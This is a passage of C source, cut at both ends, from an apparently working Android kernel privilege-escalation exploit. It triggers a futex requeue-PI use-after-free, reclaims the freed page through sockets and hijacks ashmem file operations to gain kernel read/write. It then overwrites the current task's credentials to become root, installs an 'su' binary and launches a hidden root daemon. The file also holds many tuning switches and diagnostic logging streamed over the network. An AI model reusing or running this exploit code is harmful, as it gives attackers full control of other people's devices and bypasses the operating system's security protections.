    holder_log("KRW active read=%08x", check);
    if (!validate_runtime_profile(afd)) {
        holder_log("validate failed; holding page");
        for (;;)
            pause();
    }
    if (!prepare_root_listener()) {
        holder_log("listener failed; holding page");
        for (;;)
            pause();
    }
    uint32_t task = find_current_task(afd);
    if (!task) {
        holder_log("task walk failed; holding page");
        for (;;)
            pause();
    }
    holder_log("current task=%08x", task);
    if (!patch_current_credentials(afd, task)) {
        holder_log("credential patch failed; holding page");
        for (;;)
            pause();
    }
    holder_log("ROOT uid=%d euid=%d gid=%d", getuid(), geteuid(), getgid());
    install_su(afd);
    pid_t daemon = fork();
    if (daemon == 0) {
        setsid();
        int dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            dup2(dn, 0);
            dup2(dn, 1);
            dup2(dn, 2);
        }
        root_server();
        _exit(0);
    }
    holder_log("daemon pid=%d socket=@%s", (int)daemon, ROOT_SOCK_NAME);
    for (;;)
        sleep(3600);
}

int main(int argc, char **argv) {
    g_argv = argv;
    if (argc >= 1 && !strcmp(base_name(argv[0]), "su"))
        return su_main(argc, argv);
    if (argc >= 2 && !strcmp(argv[1], "--su"))
        return su_main(argc - 1, argv + 1);
    if (argc >= 2 && !strcmp(argv[1], "--client"))
        return root_client(argc, argv);
    if (argc >= 2 && !strcmp(argv[1], "--listener-test"))
        return prepare_root_listener() ? 0 : 1;

    setvbuf(stderr, NULL, _IONBF, 0);
    install_crash_handlers();
    crash_stack();
    const char *profile_directory = NULL;
    const char *profile_path = NULL;
    int check_profile = 0, leak_test = 0;
    const char *tries_env = getenv("GL_TRIES");
    g_tries = tries_env ? atoi(tries_env) : 1;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--check-profile")) {
            check_profile = 1;
        } else if (!strcmp(argv[i], "--leak-test")) {
            leak_test = 1;
        } else if (!strcmp(argv[i], "--tries") && i + 1 < argc) {
            g_tries = atoi(argv[++i]);
        } else if (!strcmp(argv[i], "--profiles") && i + 1 < argc) {
            profile_directory = argv[++i];
        } else if (!strcmp(argv[i], "--profile") && i + 1 < argc) {
            profile_path = argv[++i];
        } else if (!strcmp(argv[i], "--exec") && i + 1 < argc) {
            g_exec_script = argv[++i];
        } else {
            usage(argv[0]);
            return 64;
        }
    }
    if (g_tries < 1)
        g_tries = 1;

    struct gl_runtime runtime;
    char profile_error[512] = {0};
    char selected_profile[1024] = {0};
    int ok = gl_runtime_read(&runtime, profile_error, sizeof(profile_error));
    if (ok) {
        if (profile_path || profile_directory) {
            ok = gl_profile_select(profile_directory ? profile_directory : "profiles", profile_path,
                                   &runtime, &g_profile, selected_profile, sizeof(selected_profile),
                                   profile_error, sizeof(profile_error));
        } else {
            ok = gl_profile_select_embedded(&runtime, &g_profile, profile_error,
                                            sizeof(profile_error));
            snprintf(selected_profile, sizeof(selected_profile), "<built-in>");
        }
    }
    if (ok)
        ok = validate_loaded_profile(profile_error, sizeof(profile_error));
    if (!ok) {
        dprintf(2, "[-] profile rejected: %s\n", profile_error);
        return 64;
    }
    if (check_profile) {
        gl_profile_print(&g_profile, &runtime, selected_profile);
        return 0;
    }
    apply_tuning();

    const char *cdelay = getenv("GL_CONSUMER_DELAY_US");
    if (cdelay && *cdelay) {
        unsigned long v = strtoul(cdelay, NULL, 0);
        if (v >= 1000 && v <= 1000000) {
            g_profile.consumer_delay_us = (uint32_t)v;
            dprintf(2, "[tune] consumer_delay_us=%u\n", g_profile.consumer_delay_us);
        }
    }

    const char *blob_len_env = getenv("GL_BLOB_LEN");
    if (blob_len_env && *blob_len_env) {
        unsigned long v = strtoul(blob_len_env, NULL, 0);
        if (v < GL_BLOB_MIN)
            v = GL_BLOB_MIN;
        if (v > GL_BLOB_SAFE_MAX)
            v = GL_BLOB_SAFE_MAX;
        g_blob_len = (size_t)v;
        dprintf(2, "[tune] blob_len=%zu\n", g_blob_len);
    }

    const char *count_env = getenv("GL_COUNT_OBJ");
    if (count_env && *count_env) {
        unsigned long v = strtoul(count_env, NULL, 0);
        if (v) {
            g_count_obj = (uint32_t)v;
            dprintf(2, "[tune] count_obj=%08x\n", g_count_obj);
        }
    }
    if (getenv("GL_NO_REARM"))
        g_rearm_after_write = 0;
    if (getenv("GL_SS_TRACE"))
        g_ss_trace = 1;
    {
        const char *hc = getenv("GL_HB_CORE");
        if (hc && *hc) {
            int v = atoi(hc);
            if (v >= 0 && v < 8) {
                g_hb_core = v;
                dprintf(2, "[tune] hb_core=%d\n", g_hb_core);
            }
        }
    }

    const char *copy_depth_env = getenv("GL_COPY_DEPTH");
    if (copy_depth_env && *copy_depth_env) {
        unsigned long v = strtoul(copy_depth_env, NULL, 0);
        if (v >= 0x100 && v <= 0x1000) {
            g_profile.stamp_copy_depth = (uint32_t)v;
            dprintf(2, "[tune] copy_depth override=%#x\n", g_profile.stamp_copy_depth);
        }
    }

    dprintf(2, "[+] init_task=%08x ashmem_misc_fops=%08x original=%08x\n", INIT_TASK,
            ASHMEM_MISC_FOPS, ASHMEM_FOPS);

    lower_oom_score();

    if (!getenv("GL_NO_PRE_SU") && access(SU_LOCAL, X_OK) != 0) {
        int pre_ok = write_self_copy(SU_LOCAL);
        dprintf(2, "[su] pre-trigger copy %s ok=%d\n", SU_LOCAL, pre_ok);
    }

    if (!prepare_stack_stamp()) {
        dprintf(2, "[-] failed to prepare stack stamper errno=%d\n", errno);
        return 2;
    }

    if (!prepare_reclaimed_page()) {
        dprintf(2, "[-] failed to prepare writable kernel page\n");
        if (leak_test)
            return 2;
        retry_or_hold();
    }
    g_write_target = ASHMEM_MISC_FOPS;
    const char *target_env = getenv("GL_WRITE_TARGET");
    if (target_env && *target_env) {
        g_write_target = (uint32_t)strtoul(target_env, NULL, 0);
        dprintf(2, "[tune] write target override=%08x\n", g_write_target);
    }
    const char *value_env = getenv("GL_WRITE_VALUE");
    if (value_env && *value_env) {
        g_write_value = (uint32_t)strtoul(value_env, NULL, 0);
        dprintf(2, "[tune] write value override=%08x\n", g_write_value);
    }
    if (getenv("GL_WRITE_REVERSE")) {
        g_write_reverse = 1;
        dprintf(2, "[tune] reversed rb payload geometry\n");
    }
    if (getenv("GL_DIRECT_WRITE")) {
        g_direct_write = 1;
        dprintf(2, "[tune] direct write mode; no ashmem/blob stage\n");
    }
    if (getenv("GL_SELFTEST_WRITE")) {
        g_selfproof_off = 0x300;
        g_write_target = g_fake_fops + g_selfproof_off;
        if (g_write_reverse && !g_write_value)
            g_write_value = g_fake_fops + 0x400;
        dprintf(2, "[selftest] write target moved inside reclaim page: %08x (off %#x) value=%08x\n",
                g_write_target, g_selfproof_off, g_write_value);
    }
    if (getenv("GL_FAST")) {
        g_fast = 1;
        dprintf(2, "[tune] fast mode: minimal post-hit work, reduced open retries\n");
    }
    if (getenv("GL_HOT_OPEN")) {
        g_hot_open = 1;
        dprintf(2, "[tune] hot open: consumer opens+probes ashmem in the trigger slice\n");
    }
    if (getenv("GL_NO_SYNC")) {
        g_no_sync = 1;
        dprintf(2, "[tune] no-sync: diag stays in page cache until root\n");
    }
    g_krw_trace = getenv("GL_KRW_TRACE") != NULL;
    g_no_hot_pin = getenv("GL_NO_HOT_PIN") != NULL;
    g_page_probe_on = getenv("GL_PAGE_PROBE") != NULL;
    g_alloc_probe_on = getenv("GL_ALLOC_PROBE") != NULL;
    g_misc_probe_on = getenv("GL_MISC_PROBE") != NULL;
    g_setname_probe_on = getenv("GL_SETNAME_PROBE") != NULL;
    g_drain_reclaim_on = getenv("GL_DRAIN_RECLAIM") != NULL;
    g_stall_mon_on = getenv("GL_STALL_MON") != NULL;
    if (g_page_probe_on) {
        g_page_probe = mmap(NULL, 1u << 20, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (g_page_probe == MAP_FAILED) {
            g_page_probe = NULL;
            dprintf(2, "[-] page probe mmap failed errno=%d\n", errno);
        } else {
            dprintf(2, "[probe] page probe armed at %p (1 MiB, unpopulated)\n",
                    g_page_probe);
        }
    }
    if (g_setname_probe_on) {
        memset(g_sn_name, 0, sizeof(g_sn_name));
        strcpy(g_sn_name, "glsn");
    }
    if (g_drain_reclaim_on)
        memset(g_drain_buf, 0, sizeof(g_drain_buf));
    dprintf(2, "[probe] page=%d alloc=%d misc=%d setname=%d drain=%d mon=%d\n",
            g_page_probe_on, g_alloc_probe_on, g_misc_probe_on, g_setname_probe_on,
            g_drain_reclaim_on, g_stall_mon_on);
    make_reclaimed_write_payload(g_write_target);
    if (leak_test) {
        dprintf(2, "[leak-test] reclaim prepared; fake_lock=%08x fake_fops=%08x. Not triggering.\n",
                g_fake_lock, g_fake_fops);
        return 0;
    }

    if (getenv("GL_WARM_ASHMEM")) {
        /* Allocate the warm areas on the same core that will perform the
         * post-hit open, so freeing them feeds that core's slab freelist. */
        pin_core(0);
        warm_ashmem_cache();
    }
    if (!init_fault_buffer())
        dprintf(2, "[-] persistent fault buffer unavailable\n");
    if (getenv("GL_PRE_LISTENER") && !prepare_root_listener())
        dprintf(2, "[-] pre-trigger root listener failed errno=%d\n", errno);

    /* Resolve the device node before the trigger: after the hit every extra
     * syscall (opendir/access) costs part of the few-millisecond window. */
    g_ashmem_path = find_ashmem_path();
    dprintf(2, "[write] ashmem path resolved early: %s\n", g_ashmem_path);
    if (getenv("GL_HOLDER")) {
        int hp[2];
        if (pipe(hp) == 0) {
            pid_t hc = fork();
            if (hc == 0) {
                close(hp[1]);
                holder_child(hp[0]);
                _exit(0);
            }
            close(hp[0]);
            dprintf(2, "[holder] forked child pid=%d; it inherits the reclaim sockets\n",
                    (int)hc);
        } else {
            dprintf(2, "[-] holder pipe failed errno=%d\n", errno);
        }
    }
    netlog_init();
    /* prepare_reclaimed_page() runs before netlog_init(), so its geometry was
     * stashed; emit it now that the socket is connected (before the trigger). */
    if (g_leak_index_valid)
        netlog("leak mm=%08x slab_page=%08x slot=%x index=%u", g_leak_mm_val, g_leak_page_base_val,
               g_leak_mm_val & (KS_PAGE - 1), g_leak_index_val);
    /* Pre-open /dev/null so hot_silence_stdio() can redirect stderr without a
     * post-hit open() (which would allocate a filp and can wedge). */
    g_null_fd = open("/dev/null", O_WRONLY | O_CLOEXEC);
    netlog("start path=%s nullfd=%d", g_ashmem_path, g_null_fd);

    /* Warm filp_cachep last: find_ashmem_path() and netlog_init() each open a
     * file, so do them first and leave the freed objects for the post-hit
     * open(). The RCU grace period elapses during the 300 ms wait here plus
     * the 200 ms handshake sleep below. */
    const char *fw_env = getenv("GL_FILE_WARM");
    if (fw_env && *fw_env)
        warm_file_cache(atoi(fw_env));

    pthread_t w, o, c;
    /* Keep the supervising thread off the two cores the trigger uses; its
     * polling must not steal scheduling slots from waiter/consumer.
     * GL_MAIN_CORE: the PI chain boosts the fake task (task_cpu=0), which locks
     * cpu0's rq; run main elsewhere so the open/KRW path is not on that rq. */
    const char *mc = getenv("GL_MAIN_CORE");
    pin_core(mc && *mc ? (unsigned)strtoul(mc, NULL, 0) : 0);
    pthread_create(&w, NULL, waiter_fn, NULL);
    pthread_create(&o, NULL, owner_fn, NULL);
    pthread_create(&c, NULL, consumer_fn, NULL);
    if (g_stall_mon_on) {
        for (int i = 0; i < 1000; i++) {
            if (atomic_load(&waiter_tid) && atomic_load(&g_consumer_tid) &&
                atomic_load(&g_owner_tid))
                break;
            usleep(1000);
        }
        g_main_tid = (int)syscall(__NR_gettid);
        int mn = 0;
        mn += mon_open_task(mn, "main", g_main_tid);
        mn += mon_open_task(mn, "cons", atomic_load(&g_consumer_tid));
        mn += mon_open_task(mn, "wait", atomic_load(&waiter_tid));
        mn += mon_open_task(mn, "own", atomic_load(&g_owner_tid));
        g_mon_n = mn;
        if (mn > 0)
            pthread_create(&g_mon_thread, NULL, monitor_fn, NULL);
        dprintf(2, "[mon] opened %d task probes (main=%d cons=%d wait=%d own=%d)\n", mn,
                g_main_tid, atomic_load(&g_consumer_tid), atomic_load(&waiter_tid),
                atomic_load(&g_owner_tid));
    }
    while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started))
        usleep(1000);
    /* Optional independent heartbeat: proves whether a post-hit stall is a
     * box-wide lock (beats stop for every thread) or a stuck caller. */
    const char *hb_env = getenv("GL_HB_MS");
    if (hb_env && atoi(hb_env) > 0) {
        g_hb_ms = atoi(hb_env);
        pthread_t hb;
        pthread_create(&hb, NULL, hb_fn, NULL);
    }
    usleep(200000);
    g_waiter_repair = getenv("GL_WAITER_REPAIR") != NULL;
    if (g_waiter_repair) {
        /* Own the repair lock before the trigger so the waiter can block on it
         * the instant the marker is confirmed.  An uncontended LOCK_PI here is
         * an ordinary syscall and has no PI chain to walk. */
        errno = 0;
        long rr = syscall(__NR_futex, &f_repair, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
        netlog("m repair lock ret=%ld errno=%d tid=%d", rr, errno,
               (int)syscall(__NR_gettid));
        if (rr != 0)
            g_waiter_repair = 0;
    }
    dlog("CMP trigger start");
    dprintf(2, "[m] CMP_REQUEUE_PI\n");
    errno = 0;
    syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
    dlog("CMP returned errno=%d", errno);
    dprintf(2, "[m] returned errno=%d (want 35)\n", errno);
    int gated = getenv("GL_FAST_GATE") != NULL;
    int afd = -1;
    uint32_t check = 0;
    int opened = 0;
    if (gated) {
        /* The marker scan costs ~10 ms, most of the window between the write
         * and the box going down. The consumer signals the instant set_nice
         * returns, so open immediately and let the probe read prove whether
         * the hijack is live. */
        /* The waiter's 5 s futex timeout expires ~4.8 s after CMP returns, and
         * the consumer fires ~45 ms after that. A 3 s window (the old
         * 15000x200us loop, which overshoots under load) exited before the
         * write ever happened and left the stamped chain behind. */
        netlog("m gate wait");
        for (unsigned i = 0; i < 20000 && !atomic_load(&consumer_fired); i++)
            usleep(1000);
        if (!atomic_load(&consumer_fired)) {
            netlog("m gate timeout");
            dprintf(2, "[-] trigger never fired; retrying\n");
            retry_or_hold();
        }
        if (g_hot_open) {
            /* The consumer does the open+probe itself; wait only briefly for
             * its result so a hung open is visible instead of silent. */
            for (unsigned i = 0; i < 1000 && !g_consumer_probed; i++)
                usleep(200);
            netlog("m hot fd=%d ok=%d check=%08x probed=%d", g_consumer_fd,
                   g_consumer_ok, g_consumer_check, g_consumer_probed);
            if (getenv("GL_HOT_NOOP")) {
                /* No post-hit fd syscalls at all. Classify with the MSG_PEEK
                 * marker scan (safe: only touches our own reclaim sockets),
                 * then idle on a hit so the page stays alive. */
                int noop_hit = find_fake_fops_word_fast(GL_FOPS_ERASE_MARKER_OFF,
                                                        g_write_target);
                if (noop_hit < 0)
                    noop_hit = find_fake_fops_word_fast(GL_FOPS_ERASE_MARKER_OFF,
                                                        g_write_target | 1u);
                netlog("m scan done hit=%d fake_fops=%08x", noop_hit, g_fake_fops);
                if (noop_hit >= 0) {
                    g_hit_ok = 1;
                    netlog("m hit-stored g_hit_ok=%d", g_hit_ok);
                    netlog("m idle start");
                    for (unsigned i = 0;; i++) {
                        usleep(500000);
                        netlog("m idle %u", i);
                    }
                }
                retry_or_hold();
            }
            /* Grinder protocol: fast-gate has no marker scan, so publish a
             * compatible verdict (hit>=0 == the hijacked fd answered). */
            netlog("m scan done hit=%d fake_fops=%08x", g_consumer_ok ? 0 : -1, g_fake_fops);
            if (g_consumer_ok) {
                /* An fsync of the diag file stalls ~1 s once the hijack is
                 * installed; buffer lines until root instead. */
                g_no_sync = 1;
                afd = g_consumer_fd;
                check = g_consumer_check;
                opened = 1;
                goto krw_ready;
            }
            dlog("hit-gate: hot fd=%d ok=%d check=%08x probed=%d", g_consumer_fd,
                 g_consumer_ok, g_consumer_check, g_consumer_probed);
            if (g_consumer_fd < 0)
                goto open_ashmem;
            afd = g_consumer_fd;
            check = g_consumer_check;
            opened = 1;
            goto probe_done;
        }
        dlog("hit-gate: fired; opening without scan");
        goto open_ashmem;
    }
    uint32_t write_page_off = (uint32_t)(g_write_target - (g_fake_fops - 0x200u));
    int hit = -1;
    /* The waiter's futex timeout lands ~4.8 s after CMP, and the erase can
     * complete up to ~1 s after set_nice. Scanning before the consumer fires
     * is wasted; wait for it, then keep scanning for 3 s so a late redirect is
     * caught before the process exits and frees the page.
     *
     * GL_SCAN_EARLY: every historical hit had scan_done-set_nice floored at
     * 61-64 ms, exactly the consumer's post-trigger usleep(60000) before it
     * sets consumer_done. The erase itself happens during set_nice, so if the
     * marker is already in a reclaim socket we have been throwing away ~60 ms
     * of the (60-90 ms) window before the freeze. consumer_fired is set right
     * at set_nice (line ~453); scan from there instead. The 3 s window still
     * covers a late marker, so this is strictly more coverage. */
    int scan_early = getenv("GL_SCAN_EARLY") != NULL;
    for (unsigned wait_ms = 0; wait_ms < 8000 &&
         !(scan_early ? atomic_load(&consumer_fired) : atomic_load(&consumer_done));
         wait_ms += 2)
        usleep(2000);
    unsigned long long scan_start = mono_ms();
    unsigned scan_passes = 0;
    for (;;) {
        scan_passes++;
        if (g_selfproof_off) {
            uint32_t want = g_write_reverse ? g_write_value : g_fake_fops;
            hit = find_reclaim_value(write_page_off, want);
            if (hit < 0 && (want & 1u) == 0)
                hit = find_reclaim_value(write_page_off, want | 1u);
        } else if (!g_direct_write) {
            hit = find_fake_fops_word_fast(GL_FOPS_ERASE_MARKER_OFF, g_write_target);
            if (hit < 0)
                hit = find_fake_fops_word_fast(GL_FOPS_ERASE_MARKER_OFF, g_write_target | 1u);
        }
        if (hit >= 0)
            break;
        if (mono_ms() - scan_start >= 3000ULL)
            break;
        usleep(2000);
    }
    for (unsigned wait_ms = 0; wait_ms < 5000 && !atomic_load(&consumer_done); wait_ms += 2)
        usleep(2000);
    if (hit < 0 && !atomic_load(&consumer_done)) {
        dprintf(2, "[-] consumer stalled before signalling; retrying\n");
        if (!g_no_sync)
            fsync(2);
        retry_or_hold();
    }
    if (hit < 0) {
        if (g_selfproof_off) {
            uint32_t want = g_write_reverse ? g_write_value : g_fake_fops;
            hit = find_reclaim_value(write_page_off, want);
            if (hit < 0 && (want & 1u) == 0)
                hit = find_reclaim_value(write_page_off, want | 1u);
        } else if (!g_direct_write) {
            hit = find_fake_fops_word_fast(GL_FOPS_ERASE_MARKER_OFF, g_write_target);
            if (hit < 0)
                hit = find_fake_fops_word_fast(GL_FOPS_ERASE_MARKER_OFF, g_write_target | 1u);
        }
    }
    if (g_selfproof_off)
        dprintf(2, "[write] reclaim socket=%d (selftest)\n", hit);
    else
        dprintf(2, "[write] reclaim socket=%d (real target)\n", hit);
    netlog("m scan done hit=%d fake_fops=%08x passes=%u ms=%llu", hit, g_fake_fops,
           scan_passes, mono_ms() - scan_start);
    /* Start the monitor heartbeats and hold the reclaim page BEFORE any work
     * that can wedge (diag-file write, malloc, recv). Previously the monitor
     * started only after the fops dump, so a wedge between the scan and the
     * dump left no heartbeat at all and hid the live fops override. */
    if (hit >= 0)
        g_hit_ok = 1;
    if (hit >= 0 && g_stall_mon_on)
        atomic_store(&g_mon_stage, 2);
    if (!getenv("GL_NO_DLOG_HOT"))
        dlog("hit=%d target=%08x fake_fops=%08x", hit, g_write_target, g_fake_fops);
    if (hit >= 0)
        netlog("m hit-stored g_hit_ok=%d", g_hit_ok);
    if (hit >= 0 && g_waiter_repair) {
        /* Confirmed hit: tell W to replace its dangling pi_blocked_on with a
         * real waiter on f_repair.  Before any fd syscall, so a repaired box
         * can separate "trigger tail kills" from "open/KRW kills". */
        atomic_store(&g_repair_go, 1);
        netlog("m waiter repair go");
    }
    if (hit >= 0) {
        /* GL_POST_HIT_IDLE_US: on a confirmed hit, sit still for N us before
         * the first fd syscall. idle39/idle2 survived 15-24 s of netlog+usleep
         * only, while every immediate open/KRW hit dies in 0.1-1.5 s; this
         * separates "trigger tail timer" from "the first fd op kills" and may
         * let the fuse decay before the KRW race. hb shows k=20 while idling,
         * k=21 after. */
        const char *phi = getenv("GL_POST_HIT_IDLE_US");
        if (phi && *phi) {
            unsigned long idle_us = strtoul(phi, NULL, 0);
            g_krw_step = 20;
            netlog("m posthit idle start us=%lu", idle_us);
            while (idle_us) {
                useconds_t chunk = idle_us > 500000ul ? 500000u : (useconds_t)idle_us;
                usleep(chunk);
                idle_us -= chunk;
                netlog("m posthit idle left=%lu", idle_us);
            }
            g_krw_step = 21;
            netlog("m posthit idle done");
        }
    }
    if (hit >= 0 && !getenv("GL_NO_FOPSDUMP")) {
        /* Dump the LIVE fake-fops table straight out of the winning reclaim
         * socket (MSG_PEEK). The rb_erase write already landed on this kernel
         * page, so this shows whether it clobbered .open (+0x34) or any other
         * slot beyond the intended marker at +0x04. */
        static uint8_t peek[RECLAIM_DATA];
        netlog("m dump enter sock=%d", hit);
        ssize_t pn = recv(g_reclaim_svs[hit][1], peek, RECLAIM_DATA,
                          MSG_PEEK | MSG_DONTWAIT);
        netlog("m fopsdump sock=%d n=%zd", hit, pn);
        if (pn == (ssize_t)RECLAIM_DATA) {
            for (unsigned k = 0x200; k < 0x260; k += 0x10)
                netlog("m fops %03x %08x %08x %08x %08x", k,
                       *(uint32_t *)(peek + k), *(uint32_t *)(peek + k + 4),
                       *(uint32_t *)(peek + k + 8), *(uint32_t *)(peek + k + 12));
        }
        if (getenv("GL_DUMP_ONLY")) {
            netlog("m dump hold");
            for (unsigned i = 0;; i++) {
                usleep(500000);
                netlog("m dumphold %u", i);
            }
        }
    }
    if (hit >= 0 && getenv("GL_IDLE_ONLY")) {
        /* Keep the reclaim page and the hijacked fops installed, but do no
         * post-hit work at all. If the box still resets on the same timer,
         * the reset comes from the trigger and not from our syscalls. */
        netlog("m idle start");
        for (unsigned i = 0;; i++) {
            usleep(500000);
            netlog("m idle %u", i);
        }
    }

    if (hit >= 0 && getenv("GL_OPEN_PROBE")) {
        /* Separate a wedged VFS/file-cache from a held misc_mtx and from an
         * ashmem-specific stall. /dev/null needs the file cache but no misc
         * locks; /dev/urandom is a misc device with a trivial open. */
        errno = 0;
        netlog("m probe null try");
        int nfd = open("/dev/null", O_RDONLY | O_CLOEXEC);
        int nerr = errno;
        netlog("m probe null fd=%d errno=%d", nfd, nerr);
        dlog("hit-step: null fd=%d errno=%d", nfd, nerr);
        if (nfd >= 0)
            close(nfd);
        errno = 0;
        netlog("m probe urnd try");
        int ufd = open("/dev/urandom", O_RDONLY | O_CLOEXEC);
        int uerr = errno;
        netlog("m probe urnd fd=%d errno=%d", ufd, uerr);
        dlog("hit-step: urandom fd=%d errno=%d", ufd, uerr);
        if (ufd >= 0)
            close(ufd);
    }

    if (hit >= 0 && g_page_probe_on && g_page_probe) {
        netlog("m pg try");
        volatile uint8_t *pg = g_page_probe;
        for (unsigned i = 0; i < 64; i++)
            pg[(size_t)i << 12] = (uint8_t)(i + 1);
        netlog("m pg ok");
    }
    if (hit >= 0 && g_alloc_probe_on) {
        errno = 0;
        netlog("m evfd try");
        int efd = eventfd(0, EFD_CLOEXEC | EFD_NONBLOCK);
        int eerr = errno;
        netlog("m evfd fd=%d errno=%d", efd, eerr);
        if (efd >= 0)
            close(efd);
    }
    if (hit >= 0 && g_misc_probe_on) {
        errno = 0;
        netlog("m uinput try");
        int mfd = open("/dev/uinput", O_RDWR | O_CLOEXEC);
        int merr = errno;
        netlog("m uinput fd=%d errno=%d", mfd, merr);
        if (mfd >= 0)
            close(mfd);
    }
    if (hit >= 0 && g_drain_reclaim_on) {
        netlog("m drain try keep=%d", hit);
        int dn = drain_reclaim_sockets(hit);
        netlog("m drain done=%d kept=%d", dn, hit);
    }

    if (!g_fast && !getenv("GL_NO_DIAG_SCAN")) {
    uint32_t touched = 0;
    int fops_slot = find_reclaim_nonzero(0x204, &touched);
    dprintf(2, "[diag] fops+4 touched slot=%d value=%08x\n", fops_slot, touched);
    uint32_t target_probe = 0;
    int target_slot = find_reclaim_nonzero(0x500, &target_probe);
    dprintf(2, "[diag] target[0x500] slot=%d value=%08x (want %08x)\n", target_slot,
            target_probe, g_fake_fops);
    uint32_t fops0_probe = 0;
    int fops0_slot = find_reclaim_nonzero(0x200, &fops0_probe);
    dprintf(2, "[diag] fops+0[0x200] slot=%d value=%08x\n", fops0_slot, fops0_probe);
    unsigned any_off = 0;
    int any_slot = find_reclaim_value_any(g_write_target - 4u, &any_off);
    dprintf(2, "[diag] payload[0]=target-4 slot=%d off=%#x\n", any_slot, any_off);
    any_off = 0;
    any_slot = find_reclaim_value_any(g_fake_fops, &any_off);
    dprintf(2, "[diag] payload[4]=fake_fops slot=%d off=%#x\n", any_slot, any_off);
    any_off = 0;
    any_slot = find_reclaim_value_any(g_fake_fops | 1u, &any_off);
    dprintf(2, "[diag] payload[4]=fake_fops|1 slot=%d off=%#x\n", any_slot, any_off);
    any_off = 0;
    any_slot = find_reclaim_value_any(g_write_target, &any_off);
    dprintf(2, "[diag] write_target slot=%d off=%#x\n", any_slot, any_off);
    any_off = 0;
    any_slot = find_reclaim_value_any(g_write_target | 1u, &any_off);
    dprintf(2, "[diag] write_target|1 slot=%d off=%#x\n", any_slot, any_off);
    }

    if (g_direct_write) {
        dprintf(2, "[write] direct write stage complete; skipping ashmem/blob path\n");
        dlog("direct-write complete hit=%d target=%08x value=%08x fake_fops=%08x", hit,
             g_write_target, g_write_value, g_fake_fops);
        fsync(2);
        if (getenv("GL_HOLD")) {
            dlog("HOLD(direct): pausing after write stage, no ashmem open, no exit");
            for (;;)
                pause();
        }
        return 0;
    }
    if (hit < 0) {
        dprintf(2, "[-] fops marker absent from every reclaim socket; retrying\n");
        retry_or_hold();
    }
open_ashmem:
    ;
    /* Hit confirmed: from here on, log only via netlog. All file writes
     * (dlog/diag.txt, stderr->run log) can trigger a wedged-reclaim stall. */
    hot_silence_stdio();
    /* Pin to cpu0 (previously only the warm-free block did). GL_NO_HOT_PIN
     * skips this: main is ALREADY pinned to cpu0 at startup, so the syscall is
     * redundant - but sched_setaffinity takes rq->lock and hangs on a runqueue
     * poisoned by the rtmutex UAF (probe56: 6/6 hits died between
     * `m hot-silenced` and `m hot pinned`). */
    if (!g_no_hot_pin) {
        pin_core(0);
        netlog("m hot pinned cpu=%d", sched_getcpu());
    } else {
        netlog("m hot pinned skipped");
    }
    const char *ashmem_path = g_ashmem_path ? g_ashmem_path : find_ashmem_path();
    if (!getenv("GL_NO_PROBES")) {
        dlog("hit-step: path=%s", ashmem_path);
        dlog("hit-step: opening");
    }
    netlog("m open-phase path=%s", ashmem_path);
    if (getenv("GL_HOLD")) {
        dlog("HOLD: pausing before open (trigger survived so far)");
        for (;;)
            pause();
    }
    if (g_warm_n > 0 && !getenv("GL_NO_WARM_FREE")) {
        int keep = -1;
        /* Keep one warm fd for the SET_NAME probe: its area is valid and its
         * file still has the original ashmem_fops, so a hang here is the
         * ashmem_mutex/ioctl path rather than the hijacked open. */
        if (g_setname_probe_on)
            keep = g_warm_fds[--g_warm_n];
        int freed = g_warm_n;
        if (!g_no_hot_pin)
            pin_core(0);
        netlog("m warm pre n=%d", g_warm_n);
        /* Free every warm area right before the hijacked open: each close
         * puts a fresh ashmem_area back into the cache, so kmem_cache_alloc
         * cannot fall through to a new slab and stall in direct reclaim. */
        while (g_warm_n > 0) {
            int wfd = g_warm_fds[--g_warm_n];
            netlog("m close fd=%d", wfd);
            close(wfd);
        }
        netlog("m warm freed=%d keep=%d", freed, keep);
        if (keep >= 0) {
            errno = 0;
            netlog("m sn try fd=%d", keep);
            int snrc = ioctl(keep, ASHMEM_SET_NAME, g_sn_name);
            int snerr = errno;
            netlog("m sn rc=%d errno=%d", snrc, snerr);
            close(keep);
        }
    }
    if (getenv("GL_HOLD_AFTER_WARM")) {
        netlog("m hold warm start");
        for (unsigned i = 0;; i++) {
            usleep(500000);
            netlog("m hold warm %u", i);
        }
    }
    /* ashmem_open uses kmem_cache_alloc, so recycled areas can carry a stale
     * area->file and make ASHMEM_SET_NAME fail with EINVAL. Try several opens
     * and keep the first area that accepts the blob and passes the probe read. */
    for (int oi = 0; oi < (g_fast ? 4 : 96); oi++) {
        netlog("m open try=%d cpu=%d path=%s", oi, sched_getcpu(), ashmem_path);
        afd = open(ashmem_path, O_RDWR | O_CLOEXEC | O_LARGEFILE);
        int oerr = afd < 0 ? errno : 0;
        /* Log over TCP first: a wedged diag-file write must not hide whether
         * open() itself returned. */
        netlog("m open ret fd=%d errno=%d try=%d", afd, oerr, oi);
        dlog("opened fd=%d errno=%d try=%d", afd, oerr, oi);
        dprintf(2, "[diag] ashmem open fd=%d errno=%d try=%d\n", afd, oerr, oi);
        if (!g_no_sync)
            fsync(2);
        if (afd < 0)
            break;
        if (getenv("GL_OPEN_HOLD_US")) {
            /* Open returned on a confirmed hit. Prove the box survives merely
             * holding the hijacked fd, before touching it with any f_op call
             * (fstat/GET_SIZE/pread). Heartbeats are netlog+usleep only, which
             * idle2 proved safe post-hit. */
            unsigned long holdus = strtoul(getenv("GL_OPEN_HOLD_US"), NULL, 0);
            unsigned steps = (unsigned)(holdus / 500000ul);
            netlog("m ohold start fd=%d cpu=%d steps=%u", afd, sched_getcpu(), steps);
            for (unsigned hi = 0; hi < steps; hi++) {
                usleep(500000);
                netlog("m ohold %u", hi);
            }
            netlog("m ohold done");
        }
        if (getenv("GL_HOLD2")) {
            /* Heartbeat over TCP only: after a hit the ashmem fops is a live
             * landmine, so no adb and no fsync may run. Heartbeats let the
             * host watch how long the box survives a returned open. */
            netlog("m hold2 start fd=%d cpu=%d", afd, sched_getcpu());
            for (unsigned i = 0;; i++) {
                usleep(500000);
                netlog("m hold2 %u", i);
            }
        }
        if (getenv("GL_OPEN_ONLY"))
            return 0;
        opened++;
        if (getenv("GL_POST_OPEN_IDLE_US")) {
            /* Open returned on a confirmed hit: prove the box survives merely
             * holding the hijacked fd before the first f_op call. k=22 during
